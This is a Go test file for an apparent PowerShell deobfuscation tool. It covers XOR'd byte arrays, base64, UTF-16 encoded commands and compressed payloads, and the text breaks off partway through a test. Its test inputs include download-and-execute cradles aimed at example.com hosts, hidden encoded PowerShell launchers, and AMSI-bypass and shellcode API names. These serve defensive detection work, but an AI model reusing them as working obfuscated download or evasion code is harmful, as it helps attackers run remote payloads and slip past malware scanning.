package unmask

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"encoding/base64"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

func TestByteArrayDeclines(t *testing.T) {
	const list = "(107,117,109,110,111,112,113)"
	for _, src := range []string{
		`iex 'cls'; $k=gk; $b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$b=` + list + `|%{[char]($k -bxor $_)}`,
		`$x = $y -bxor 3; $b=` + list + `|%{[char]($_ -bxor $k)}`,
		`$ports=(80,81,82,83,84)`,
		`$ports=(80,81,82,83,84); foo ($ports -join $sep)`,
		`try{$b=[char[]](80,0,0,0)}catch{}`,
		`iex 'cls'; $ports=(80,81,82,83,84); foo ($ports -join $sep)`,
	} {
		for _, l := range Run(src, Options{}).Layers {
			if strings.HasPrefix(l.Technique, "byte-array") {
				t.Errorf("Run(%q) made up %q", src, l.Output)
			}
		}
	}
	for src, want := range map[string]string{
		`$b=` + list + `|%{[char]($_ -bxor 3)}; foo $z`:                  "hvnmlsr",
		`$b=` + list + `|%{[char]$_}; foo $z`:                            "kumnopq",
		`$b=` + list + `; foo ($b|%{$_ -as 'char'}) $z`:                  "kumnopq",
		`$b=` + list + `; foo ($b|%{[Convert]::ToChar([int]$_)}) $z`:     "kumnopq",
		`$b=` + list + `; foo ([Text.Encoding]::ASCII.GetString($b)) $z`: "kumnopq",
	} {
		if out, _, _ := byteArray(src); out != want {
			t.Errorf("byteArray(%q) = %q, want %q", src, out, want)
		}
	}
}

// TestPayloadBehindBlob: what decodes to no text does not hide what follows.
func TestPayloadBehindBlob(t *testing.T) {
	lit := func(b []byte) string {
		return "[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(b) + "')"
	}
	binary := []byte("\x00\x01\xfe\xff\x90\x91\x92\x93\x00\x01\xfe\xff")
	const text = "iwr http://a.example.com/x"
	enc := encodedCommandScript(text)
	enc = enc[strings.LastIndexByte(enc, ' ')+1:]
	for _, src := range []string{
		"$k=" + lit(binary) + "; $z=" + lit([]byte(text)),
		"$k=" + lit([]byte("\x01\x00\x02\x00\x03\x00\x00\x00\x04\x00")) + "; $z=" + lit([]byte(text)), // no UTF-16 either
		"$j='FromBase64String(''=AAA'')'; $z=" + lit([]byte(text)),
		"$k=" + lit(binary) + "; $z=" + lit(deflated(t, []byte(text))) + " # IO.Compression.DeflateStream",
		"foo -e " + base64.StdEncoding.EncodeToString(binary) + "; bar -enc " + enc,
		"foo -e Something -enc " + enc,
	} {
		if r := Run(src, Options{}); last(r) != text {
			t.Errorf("Run(%q)\n%s", src, layersOf(r))
		}
	}
}

// TestManyBlobs: many payloads that fail, or what they inflate to, are not
// much work, which what is allocated for them tells.
func TestManyBlobs(t *testing.T) {
	bomb := base64.StdEncoding.EncodeToString(deflated(t, make([]byte, inflateLimit)))
	var zipped bytes.Buffer
	zw := gzip.NewWriter(&zipped)
	if _, err := zw.Write(make([]byte, inflateLimit)); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	gzipBomb := base64.StdEncoding.EncodeToString(zipped.Bytes())
	for _, unit := range []string{
		"FromBase64String('" + gzipBomb + "');Compression;",
		"FromBase64String('" + bomb + "');Compression;", "FromBase64String('AAEC');Compression;", "FromBase64String('AAEC');",
		"FromBase64String('=AAA');", " -e AAECAwQF", " -e =AAAAAAA",
	} {
		src := strings.Repeat(unit, 1<<20/len(unit))
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		base64Literal(src)
		encodedCommand(src)
		runtime.ReadMemStats(&after)
		if n := (after.TotalAlloc - before.TotalAlloc) >> 20; n > 256 {
			t.Errorf("%.40q: %d MB", unit, n)
		}
	}
}

func deflated(t *testing.T, b []byte) []byte {
	t.Helper()
	var out bytes.Buffer
	w, err := flate.NewWriter(&out, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err = w.Write(b); err != nil {
		t.Fatal(err)
	}
	if err = w.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

// numbers writes s as a list of numbers, each xored with key.
func numbers(s string, key byte) string {
	out := make([]string, len(s))
	for i := range len(s) {
		out[i] = strconv.Itoa(int(s[i] ^ key))
	}
	return strings.Join(out, ",")
}

func utf16Base64(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestTextWithMarks(t *testing.T) {
	lit := func(b64 string) string {
		return "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('" + b64 + "'))"
	}
	plain := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	for src, want := range map[string]string{
		"foo $q " + lit(utf16Base64("\ufeffcls")):                          "cls",
		"foo $q " + lit(utf16Base64("dir\x00")):                            "dir",
		"foo $q " + lit(utf16Base64("cmd.exe\x00")):                        "cmd.exe",
		"foo $q " + lit(utf16Base64("a.example.com\x00\x00")):              "a.example.com",
		"foo $q " + lit(plain("\ufeffcls")):                                "cls",
		"foo $q " + lit(plain("dir\x00\x00")):                              "dir",
		"foo $q " + lit(plain("http://a.example.com/x\x00")):               "http://a.example.com/x",
		"foo -enc " + utf16Base64("\ufeffcls;dir"):                         "cls;dir",
		"foo -enc " + utf16Base64("cmd.exe\x00"):                           "cmd.exe",
		"try{foo ((" + numbers("dir c:\x00", 0) + ")|%{[char]$_})}catch{}": "dir c:",
	} {
		r := Run(src, Options{})
		if last(r) != want {
			t.Errorf("Run(%q)\n%s\nwant %q", src, layersOf(r), want)
		}
		for _, i := range r.IOCs {
			if strings.ContainsAny(i.Value, "\x00\ufeff") {
				t.Errorf("Run(%q): indicator %q", src, i.Value)
			}
		}
	}
	for _, src := range []string{"foo $q " + lit(utf16Base64("\x00\x00\x00")), "foo -enc " + utf16Base64("\ufeff\x00\x00\x00")} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

func TestEncodedCommandInAnyScript(t *testing.T) {
	for _, text := range []string{
		"Write-Host 'Привет, это довольно длинное сообщение для вас'", "echo 你好世界这是一条相当长的消息用于测试", "# Çalıştır\ndir",
	} {
		if r := Run("foo -enc "+utf16Base64(text), Options{}); last(r) != text {
			t.Errorf("%q\n%s", text, layersOf(r))
		}
	}
	// Any six bytes make three characters, often Chinese ones.
	for _, src := range []string{"grep -e password file", "foo -enc deadbeefcafe", "foo -e abcdefghijklmnop"} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

const listed = "iwr http://a.example.com/x -OutFile y"

// all is every layer of a Run of src, a line each.
func all(src string) string {
	var out []string
	for _, l := range Run(src, Options{}).Layers {
		out = append(out, l.Output)
	}
	return strings.Join(out, "\n")
}

func TestByteArrayConversions(t *testing.T) {
	list := numbers(listed, 0)
	for _, src := range []string{
		`try{iex (-join((` + list + `)|%{[System.Char]$_}))}catch{}`,
		`function d([int[]]$a){return -join [System.Char[]]$a}; iex (d @(` + list + `))`,
		`$s=@(); foreach($c in @(` + list + `)){$s+=[System.Char]$c}; iex ($s -join '')`,
		`try{iex (-join [Text.Encoding]::ASCII.GetChars((` + list + `)))}catch{}`,
		`try{iex (-join((` + list + `)|%{[Microsoft.VisualBasic.Strings]::ChrW($_)}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[Microsoft.VisualBasic.Strings]::Chr($_)}))}catch{}`,
		`try{iex (-join((` + list + `)|%{$_ -as [System.Char]}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[ char ]$_}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[char]([int]$_)}))}catch{}`,
		`try{iex (-join((` + list + `)|%{[Convert]::ToChar($_)}))}catch{}`,
		`try{iex ([string]::Join('',[char[]](` + list + `)))}catch{}`,
	} {
		if got := all(src); !strings.Contains(got, listed) {
			t.Errorf("Run(%q)\n%s", src, got)
		}
	}
}

func TestByteArrayKeys(t *testing.T) {
	a, b := listed, "Get-Date | Out-Null"
	for src, want := range map[string]string{
		`function g($b,$k){$b|%{$_ -bxor $k}}; try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor 53)}))}catch{}`:                               a,
		`function g($b,$k){$b|%{$_ -bxor $k}}; try{iex (-join((` + numbers(a, 0) + `)|%{[char]$_}))}catch{}`:                                           a,
		`try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor 53)})); iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}catch{}`:         a,
		`try{iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)})); iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor 53)}))}catch{}`:         a,
		`try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor $k)})); iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}catch{}`:         b,
		`try{iex (-join((` + numbers(a, 53) + `) | foreach { $x = $_; [char]($x -bxor '0x35') }))}catch{}; $y = $z -bxor 3`:                            a,
		`$b=(` + numbers(a, 53) + "); foo $q\n$b|%{[char]($_ -bxor 53)}":                                                                               a,
		`function d($a){-join($a|%{[char]($_ -bxor 53)})}; try{iex (d @(` + numbers(a, 53) + `))}catch{}`:                                              a,
		`$a=(` + numbers(a, 53) + `); $b=(` + numbers(b, 7) + `); foo $q ($a|%{[char]($_ -bxor 53)}) ($b|%{[char]($_ -bxor 7)})`:                       "",
		`$k=gk; $ports=(80,81,82,83,84); try{iex (-join((` + numbers(a, 53) + `)|%{[char]($_ -bxor $k)}))}catch{}`:                                     "",
		`$ports=(80,81,82,83,84,80,81,82,83,84,80,81,82,83,84,80,81,82,83,84); try{iex (-join((` + numbers(b, 7) + `)|%{[char]($_ -bxor 7)}))}catch{}`: b,
		`function d($s){$s|%{$_ -bxor 53}}; $s=(` + numbers(a, 0) + `)|%{[char]$_}; iex (-join $s)`:                                                    a, // another $s
		`$ports=(80,81,82,83,84); $q = $x + [char]39`:                                                                                                  "",
	} {
		if out, _, _ := byteArray(src); out != want {
			t.Errorf("byteArray(%q)\n got %q\nwant %q", src, out, want)
		}
	}
}

func TestManyLists(t *testing.T) {
	size := 1 << 20
	if underRace() {
		size /= 16
	}
	for _, unit := range []string{"1,2,3,4 ", "(80,81,82,83)|%{", "[char[]](80,81,82,83)-bxor $x ", "-bxor 3;(80,81,82,83);", "(80,81,82,83", "[char]$x",
		"[char]", "[char] ", "[char](", "-bxor 3;", "$b=(80,81,82,83)\n", "$b ", "(80,81,82,83\n",
		"$b=(80,81,82,83);$b|%{\n", "$b=(80,81,82,83);foreach($c in $b){[char]$c;$c+=1;\n", "$b=(80,81,82,83);$c=$b[$i]\n{", "$x - [int]",
	} {
		src := "1,2,3,4 " + strings.Repeat(unit, size/len(unit))
		took := time.Hour
		for range 3 { // the machine may be busy
			start := time.Now()
			byteArray(src)
			if took = min(took, time.Since(start)); took < 3*time.Second {
				break
			}
		}
		if took > 3*time.Second {
			t.Errorf("%q took %v", unit, took)
		}
	}
}

// TestByteArrayCutOff: a list cut off before what is done with it is taken for
// text only if it reads like some.
func TestByteArrayCutOff(t *testing.T) {
	list := numbers(listed, 0)
	for _, src := range []string{
		`iex(-JOIN ((` + list, `try{iex(-JOIN ((` + list + `,`, `iex([string]::Join('',((` + list + `)|%{ [char]( $_`, `iex(-join[char[]]( ` + list,
	} {
		if got, _, _ := byteArray(src); got != listed {
			t.Errorf("byteArray(%q) = %q", src, got)
		}
	}
	for _, key := range []byte{3, 0x1b, 0x2a, 0x43, 0x5a} {
		list := numbers(listed, key)
		for _, src := range []string{
			`iex(-JOIN ((` + list, `iex(-JOIN ((` + list + `)|%{[char]($_`, `iex(-JOIN ((` + list + `)|%{[char]($_ -bxor `,
			`iex(-JOIN ((` + list + `)|%{[char]($_ -bxor 0`, `iex(-JOIN ([char[]](` + list + `)|%{`,
		} {
			if _, detail, ok := byteArray(src); ok {
				t.Errorf("key %#x: %q made up (%s)", key, src, detail)
			}
		}
	}
	if out, _, _ := byteArray(`foo $q (-join ((` + numbers("Write-Host Hello", 0) + `,11`); out != "Write-Host Hello" {
		t.Errorf("half a number at the end: %q", out)
	}
	src := `function d($a){-join($a|%{[char]($_ -bxor 3)})}; iex (d (` + numbers("Write-Host Hello", 3) + `,10` // of 106
	if out, _, _ := byteArray(src); out != "Write-Host Hello" {
		t.Errorf("half a number at the end, xored: %q", out)
	}
}

// TestByteArrayLaterKey: characters made of a list may be xored later on.
func TestByteArrayLaterKey(t *testing.T) {
	for _, src := range []string{
		`try{$b=[char[]](LIST); for($i=0;$i -lt $b.Length;$i++){$b[$i]=[char]([int]$b[$i] -bxor KEY)}; iex (-join $b)}catch{}`,
		`function dec($s){-join($s.ToCharArray()|%{[char]([int]$_ -bxor KEY)})}; iex (dec ([Text.Encoding]::ASCII.GetString([byte[]](LIST))))`,
	} {
		src = strings.Replace(src, "LIST", numbers(listed, 3), 1)
		if out, _, _ := byteArray(strings.Replace(src, "KEY", "3", 1)); out != listed {
			t.Errorf("byteArray(%q) = %q", src, out)
		}
		if out, _, ok := byteArray(strings.Replace(src, "KEY", "$k", 1)); ok {
			t.Errorf("byteArray(%q) with an unknown key made up %q", src, out)
		}
	}
}

// TestByteArrayArithmetic: what is worked out in another way than with one
// -bxor and a number is not shown as it stands in the list.
func TestByteArrayArithmetic(t *testing.T) {
	keys := []int{3, 4, 5, 6}
	for by, encode := range map[string]func(i, c int) int{
		"$_ - 1":                     func(_, c int) int { return c + 1 },
		"$_-1":                       func(_, c int) int { return c + 1 },
		"$_ + $n":                    func(_, c int) int { return c - 2 },
		"255 - $_":                   func(_, c int) int { return 255 - c },
		"$_ -shr 1":                  func(_, c int) int { return c << 1 },
		"$_ / 2":                     func(_, c int) int { return c << 1 },
		"-bnot $_ -band 255":         func(_, c int) int { return ^c & 255 },
		"$_ -bxor (3,4,5,6)[$i++%4]": func(i, c int) int { return c ^ keys[i%4] },
		"$_ -bxor $k[$i++%4]":        func(i, c int) int { return c ^ keys[i%4] },
		"$_ -bxor (3+$i++)":          func(i, c int) int { return c ^ (3 + i) },
		"$_ -bxor 3+$n":              func(_, c int) int { return c ^ 5 },
		"$_ -bxor 3 -bxor $n":        func(_, c int) int { return c ^ 1 },
		"($_ -bxor 3) - 1":           func(_, c int) int { return (c + 1) ^ 3 },
	} {
		codes := make([]string, len(listed))
		for i := range len(listed) {
			codes[i] = strconv.Itoa(encode(i, int(listed[i])))
		}
		list := "(" + strings.Join(codes, ",") + ")"
		for _, src := range []string{
			"try{iex (-join(" + list + "|%{[char](" + by + ")}))}catch{}",
			"try{$b=" + list + "; iex (-join($b|%{[char](" + by + ")}))}catch{}",
			"function d($a){-join($a|%{[char](" + by + ")})}; try{iex (d " + list + ")}catch{}",
			"function d($a){-join($a|%{[char](" + by + ")})}; try{iex (d ([char[]]" + list + "))}catch{}",
		} {
			if out, detail, ok := byteArray(src); ok {
				t.Errorf("%q made up %q (%s)", src, out, detail)
			}
		}
	}
}

func TestByteArrayLines(t *testing.T) {
	for _, src := range []string{
		"try{iex (-join(@(\n" + numbers(listed, 9) + "\n)|%{[char]($_ -bxor 9)}))}catch{}; $y = $z -bxor 3",
		"try{iex (-join(@(\r\n" + numbers(listed, 9) + "\r\n) |\r\n %{[char]($_ -bxor 9)}))}catch{}; $y = $z -bxor 3",
	} {
		if out, _, _ := byteArray(src); out != listed {
			t.Errorf("byteArray(%q) = %q", src, out)
		}
	}
}

// TestByteArrayUnrelated: a conversion or a key that nothing ties to the list
// does not make text of any numbers.
func TestByteArrayUnrelated(t *testing.T) {
	for _, src := range []string{
		`$ports=(80,81,82,83,84); foo ([char]$x)`,
		`$ports=(80,81,82,83,84); $y=$z -bxor 3`,
		`$ports=(80,81,82,83,84); foreach($p in $ports){foo $p}; $b=gc x; $b|%{[char]($_ -bxor 3)}`,
		`$b=[char[]](` + numbers(listed, 3) + `); for($i=0;$i -lt $b.Le`,
		// 0x20 swaps upper and lower case, and makes a NUL of a blank.
		`function d($a){-join($a|%{[char]($_ -bxor $k)})}; iex (d ([char[]](` + numbers("function f{return(New-Object Net.WebClient)}", 0x20) + `)))`,
	} {
		if out, detail, ok := byteArray(src); ok {
			t.Errorf("%q made up %q (%s)", src, out, detail)
		}
	}
}

// changed are ways a script may spell a change of the numbers in a list, and
// the list that it makes listed of.
func changed() map[string]string {
	codes := func(encode func(i int) int) string {
		out := make([]string, len(listed))
		for i := range out {
			out[i] = strconv.Itoa(encode(i))
		}
		return "(" + strings.Join(out, ",") + ")"
	}
	up := codes(func(i int) int { return int(listed[i]) + 1 })
	down := codes(func(i int) int { return int(listed[i]) - 1 })
	back := codes(func(i int) int { return int(listed[len(listed)-1-i]) })
	backXored := codes(func(i int) int { return int(listed[len(listed)-1-i]) ^ 3 })
	xored := codes(func(i int) int { return int(listed[i]) ^ 3 })
	out := map[string]string{}
	add := func(list string, scripts ...string) {
		for _, src := range scripts {
			out[src] = list
		}
	}
	for _, by := range []string{
		"[int]$_ - [int]$k", "[int]$_ -[byte]1", "[int]$_-[int]'1'", "$_-'1'", "$_ + -1", "${_} - 1", "$_ - ${k}", "$psitem.value -1", "$_ - $k.Value",
		"$_-$args[0]", "$_ - $script:k", "[int]$_ - $k[0]", "($_) - ($k)", "[math]::Abs($_-1)", "[decimal]::Subtract($_,1)", "[int][math]::Subtract($_,1)",
	} {
		add(up, "try{iex (-join(LIST|%{[char]("+by+")}))}catch{}", "try{$b=LIST; iex (-join($b|%{[char]("+by+")}))}catch{}",
			"function d($a){-join($a|%{[char]("+by+")})}; try{iex (d LIST)}catch{}")
	}
	add(up,
		"try{iex (-join(LIST|%{$_--;[char]$_}))}catch{}",
		"try{foreach($x in LIST){$s+=[char]($x - [int]$k)}; iex $s}catch{}",
		"try{$b=LIST; foreach($x in $b){$x-=$k; $s+=[char]$x}; iex $s}catch{}",
		"try{$b=LIST; for($i=0;$i -lt $b.Count;$i++){$b[$i]-=$k}; iex (-join [char[]]$b)}catch{}",
		"try{$b=LIST; for($i=0;$i -lt $b.Count;$i++){$b[$i]--}; iex (-join [char[]]$b)}catch{}",
		"try{$b=LIST; for($i=0;$i -lt $b.Count;$i++){--$b[$i]}; iex (-join [char[]]$b)}catch{}")
	add(down,
		"try{iex (-join(LIST|%{[char](1+[int]$_)}))}catch{}",
		"try{iex (-join(LIST|%{$_++;[char]$_}))}catch{}",
		"try{foreach($x in LIST){$x+=$k; $s+=[char]$x}; iex $s}catch{}",
		"try{$b=LIST; foreach($x in $b){$x+=1; $s+=[char]$x}; iex $s}catch{}",
		"try{$b=LIST; for($i=0;$i -lt $b.Count;$i++){$b[$i]++}; iex (-join [char[]]$b)}catch{}")
	add(back,
		"try{$b=[char[]]LIST; [array]::Reverse($b); iex (-join $b)}catch{}",
		"try{$b=[char[]]LIST; iex (-join $b[-1..-($b.Length)])}catch{}",
		"try{$b=[char[]]LIST; iex (-join $b[($b.Length-1)..0])}catch{}",
		"try{$b=[char[]]LIST; iex (-join $b[$b.Length..0])}catch{}",
		"try{$b=[char[]]LIST; $s=''; for($i=$b.Length-1;$i -ge 0;$i--){$s+=$b[$i]}; iex $s}catch{}",
		"try{$b=[char[]]LIST; $s=''; for($i=1;$i -le $b.Length;$i++){$s+=$b[$b.Length-$i]}; iex $s}catch{}",
		"try{$b=[char[]]LIST; $s=''; for($i=0;$i -lt $b.Length;$i++){$s=$b[$i]+$s}; iex $s}catch{}",
		"try{$b=LIST; $s=''; $n=$b.Length; while($n){$n--;$s+=[char]$b[$n]}; iex $s}catch{}",
		"function r($s){$a=$s.ToCharArray();[array]::Reverse($a);-join $a}; iex (r (-join [char[]]LIST))",
		"if($s){iex (([regex]::Matches((-join [char[]]LIST),'.','RightToLeft')|%{$_.Value}) -join '')}")
	add(backXored,
		"try{$b=LIST|%{$_ -bxor 3}; [array]::Reverse($b); iex (-join [char[]]$b)}catch{}",
		"function r($s){$a=$s.ToCharArray();[array]::Reverse($a);-join $a}; iex (r (-join(LIST|%{[char]($_ -bxor 3)})))")
	const sharp = "Add-Type 'public class X{public static string D(byte[] b){for(int i=0;i<b.Length;i++){BY} return Encoding.ASCII.GetString(b);}}'; try{$b=[byte[]]LIST; iex ([X]::D($b))}catch{}"
	for _, by := range []string{"b[i]=(byte)(b[i]^3);", "b[i] ^= 3;", "b[i]=(byte)(b[i] ^ 0x03);", "b[i]=(byte)(b[i]^k[i%k.Length]);", "b[i]=(byte)(3^b[i]);"} {
		add(xored, strings.Replace(sharp, "BY", by, 1))
	}
	return out
}

// TestByteArrayChanged: numbers that are changed before they are text are not
// shown as they stand in the list.
func TestByteArrayChanged(t *testing.T) {
	plain := "(" + numbers("whoami /all", 0) + ")"
	for src, list := range changed() {
		if out, detail, ok := byteArray(strings.Replace(src, "LIST", list, 1)); ok {
			t.Errorf("%q made up %q (%s)", src, out, detail)
		}
		// Not even a list that is text as it stands, unless it is a script.
		if out, _, ok := byteArray(strings.Replace(src, "LIST", plain, 1)); ok && !strings.Contains(src, "-bxor 3") {
			t.Errorf("%q shows %q", src, out)
		}
	}
	for _, src := range []string{ // what counts, or puts characters together
		"if($x){iex (-join(LIST|%{[char]$_}))}; $i++; $n+=1",
		"try{$b=LIST; $s=''; for($i=0;$i -lt $b.Length;$i++){$s+=[char]$b[$i]}; iex $s}catch{}",
		"try{$b=LIST; $s=''; for($i=0;$i -le $b.Length-1;$i++){$s=$s+[char]$b[$i]}; iex $s}catch{}",
		"try{$b=LIST; $s=''; for($i=0;$i -le ($b.Count - 1);$i+=1){$s=$s+[char][int]$b[$i]}; iex $s}catch{}",
		"try{$b=LIST; $s=''; $i=0; while($i -lt 11){$s+=[char]$b[$i];++$i}; iex $s}catch{}",
		"try{$b=LIST; foreach($x in $b){$s=$s+([char]$x)}; iex $s}catch{}",
		"try{foreach($x in [char[]]LIST){$s+=$x}; iex $s}catch{}",
	} {
		if out, _, _ := byteArray(strings.Replace(src, "LIST", plain, 1)); out != "whoami /all" {
			t.Errorf("%q: %q", src, out)
		}
	}
}

// TestByteArrayWords: names that scripts look up are text, whatever else
// stands in the way of being sure of a list.
func TestByteArrayWords(t *testing.T) {
	for _, src := range []string{
		`function d($a){-join($a|%{[char]$_})}; $t='System.Management.Automation.'+(d (LIST)); [Ref].Assembly.GetType($t)`,
		`function d($a){-join($a|%{[char]($_ -bxor KEY)})}; if($q){foo (d (LIST))}`,
	} {
		for _, name := range []string{
			"AmsiUtils", "amsiInitFailed", "AmsiScanBuffer", "amsi.dll", "System.Management.Automation", "System.Reflection.Assembly", "VirtualAlloc", "VirtualProtect", "GetProcAddress", "CreateThread", "kernel32",
		} {
			key := byte(0)
			if strings.Contains(src, "KEY") {
				key = 5
			}
			src := strings.NewReplacer("LIST", numbers(name, key), "KEY", "5").Replace(src)
			if out, _, _ := byteArray(src); out != name {
				t.Errorf("byteArray(%q) = %q", src, out)
			}
			// 0x20 swaps upper and lower case.
			src = strings.Replace(src, numbers(name, key), numbers(name, 0x20), 1)
			if out, detail, ok := byteArray(strings.Replace(src, "bxor 5", "bxor $k", 1)); ok {
				t.Errorf("byteArray(%q) made up %q (%s)", src, out, detail)
			}
		}
	}
}

// TestByteArrayBlocks: what is done with a list may stand on lines of its own.
func TestByteArrayBlocks(t *testing.T) {
	const text = "whoami /all"
	for _, body := range []string{
		"foreach($c in $b){\n $s += [char]($c OP)\n}",
		"foreach ($c in $b)\n{\n $s += [char]($c OP)\n}",
		"foreach($c in $b){\n if($c){\n  $s += [char]($c OP)\n }\n}",
		"$b | ForEach-Object {\n $s += [char]($_ OP)\n}",
		"$b | % {\n foo\n $s += [char]($_ OP)\n}",
	} {
		src := "try{$b=(LIST)\n$s=''\n" + body + "\nfoo $s}catch{}"
		for op, key := range map[string]byte{"": 0, "-bxor 5": 5} {
			src := strings.NewReplacer("LIST", numbers(text, key), "OP", op).Replace(src)
			if out, _, _ := byteArray(src); out != text {
				t.Errorf("byteArray(%q) = %q", src, out)
			}
		}
		for _, op := range []string{"- $k", "-bxor $k"} {
			src := strings.NewReplacer("LIST", numbers(text, 0), "OP", op).Replace(src)
			if out, detail, ok := byteArray(src); ok {
				t.Errorf("byteArray(%q) made up %q (%s)", src, out, detail)
			}
		}
	}
	for _, src := range []string{
		"try{$b=(80,81,82,83,84)\nforeach($c in $b){\n foo $c\n}\n$s += [char]$_}catch{}",
		"try{$b=(80,81,82,83,84)\n$x|%{\n [char]$_\n}\nfoo $b}catch{}",
	} {
		if out, detail, ok := byteArray(src); ok {
			t.Errorf("byteArray(%q) made up %q (%s)", src, out, detail)
		}
	}
}

// TestByteArrayElement: only a conversion of what is in the list makes text of
// it.
func TestByteArrayElement(t *testing.T) {
	for _, src := range []string{
		`80,81,82,88 | % { $c = New-Object Net.Sockets.TcpClient $h,$_; $n = $c.GetStream().Read($buf,0,99); $enc.GetString($buf) }`,
		`foreach($p in 80,81,82,88){ $n=$s.Read($buf,0,99); $enc.GetString($buf) }`,
		`$allowed=@(65,66,67,68,69); if($allowed -contains [int][char]$key){foo}`,
		`$keys=@(48,49,50,51,52); if ($keys -contains $k.VirtualKeyCode) { $c=[char]$k.VirtualKeyCode; foo $c }`,
		"$ports = 80,81,82,88\nforeach ($p in $ports) { Test-Port $p | Out-File ([char]$x) }",
		`$ports = 80,81,82,88; foo $ports ($x -as [char])`,
		`foreach($q in $x){[char]$q}; $ports = 80,81,82,88; foo $ports ([char]$q)`,
	} {
		if out, detail, ok := byteArray(src); ok {
			t.Errorf("byteArray(%q) made up %q (%s)", src, out, detail)
		}
	}
	const text = "whoami /all"
	for _, src := range []string{
		`if($q){foo (-join((LIST)|%{[char][int]$_}))}`,
		`if($q){foo (-join((LIST)|%{[char]$psitem}))}`,
		`if($q){foo (-join((LIST)|%{$_ -as [char]}))}`,
		`if($q){foo (-join((LIST)|%{[char]([int]"$_")}))}`,
		`if($q){foo (-join((LIST)|%{$x=$_; [char]$x}))}`,
		`if($q){foreach($c in @(LIST)){$s+=[char]$c}; foo $s}`,
		`if($q){foreach($C in [int[]](LIST)){$s+=[Convert]::ToChar([int]$c)}; foo $s}`,
		`if($q){$b=(LIST); foreach($c in $b){$s+=[char]$c}; foo $s}`,
		`if($q){$b=(LIST); foreach($c in $b){foo; $s+=[char]$c}; foo $s}`,
		`if($q){$b=(LIST); foo ([Text.Encoding]::ASCII.GetString([byte[]]$B))}`,
		`if($q){$b=(LIST); foo (-join [char[]]$b)}`,
		`if($q){$b=(LIST); foo (-join($b -as [char[]]))}`,
		`if($q){$b=(LIST); for($i=0;$i -lt $b.Length;$i++){$s+=($b[$i] -as [char])}; foo $s}`,
		`if($q){$b=(LIST); foo ([Text.Encoding]::ASCII.GetString($b, 0, $b.Length))}`,
		`if($q){$b=(LIST); while($i -lt 11){$c=$b[$i]; $s+=[char]$c; $i++}; foo $s}`,
	} {
		src = strings.Replace(src, "LIST", numbers(text, 0), 1)
		if out, _, _ := byteArray(src); out != text {
			t.Errorf("byteArray(%q) = %q", src, out)
		}
	}
}

// TestBase64CutOff: what is left of base64 that a log cut off is decoded,
// wherever the cut is, and shows nothing that the text does not begin with.
func TestBase64CutOff(t *testing.T) {
	const script = "IEX (New-Object Net.WebClient).DownloadString('http://example.com/ü😀/a.ps1'); Write-Output 'done, 12345'"
	var zipped, deflated bytes.Buffer
	zw := gzip.NewWriter(&zipped)
	zw.Write([]byte(script))
	zw.Close()
	fw, _ := flate.NewWriter(&deflated, flate.BestCompression)
	fw.Write([]byte(script))
	fw.Close()
	wide := utf16Base64(script)
	for _, tt := range []struct {
		name, before, payload, technique string
		least                            int // how many characters of base64 are enough
	}{
		{"command", "powershell -nop -w hidden -enc ", wide, "encoded-command (cut off)", 24},
		{"command in cmd", `cmd /c "powershell -nop -enc `, wide, "encoded-command (cut off)", 24},
		{"log line", "CommandLine: powershell.exe -EncodedCommand ", wide, "encoded-command (cut off)", 24},
		{"utf-16", "iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('", wide, "base64 (utf-16le, cut off)", 24},
		{"utf-8", `iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("`, base64.StdEncoding.EncodeToString([]byte(script)), "base64 (utf-8, cut off)", 12},
		{"gzip", "$m=[IO.MemoryStream][Convert]::FromBase64String('", base64.StdEncoding.EncodeToString(zipped.Bytes()), "base64 (gzip, cut off)", 60},
		{"gzip in a stream", "$s=New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('", base64.StdEncoding.EncodeToString(zipped.Bytes()), "base64 (gzip, cut off)", 60},
		{"deflate", "$s=New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('", base64.StdEncoding.EncodeToString(deflated.Bytes()), "base64 (deflate, cut off)", 60},
	} {
		for n := range len(tt.payload) {
			r := Run(tt.before+tt.payload[:n], Options{MaxDepth: 3})
			found, named := false, false
			for _, l := range r.Layers {
				if strings.HasPrefix(l.Technique, "launcher") || strings.HasPrefix(l.Technique, "fold") || strings.HasPrefix(l.Technique, "iex") {
					continue
				}
				if !found && !strings.HasPrefix(script, l.Output) {
					t.Errorf("%s, %d characters: %s gives %q", tt.name, n, l.Technique, l.Output)
				}
				found = true
				named = named || l.Technique == tt.technique
			}
			// Where the cut leaves whole characters, nothing shows it.
			if n >= tt.least && (!found || !named && n%8 != 0) {
				t.Errorf("%s, %d characters: layers %s", tt.name, n, layersOf(r))
			}
		}
	}
	// The code that inflates it is missing here, but gzip begins like nothing else.
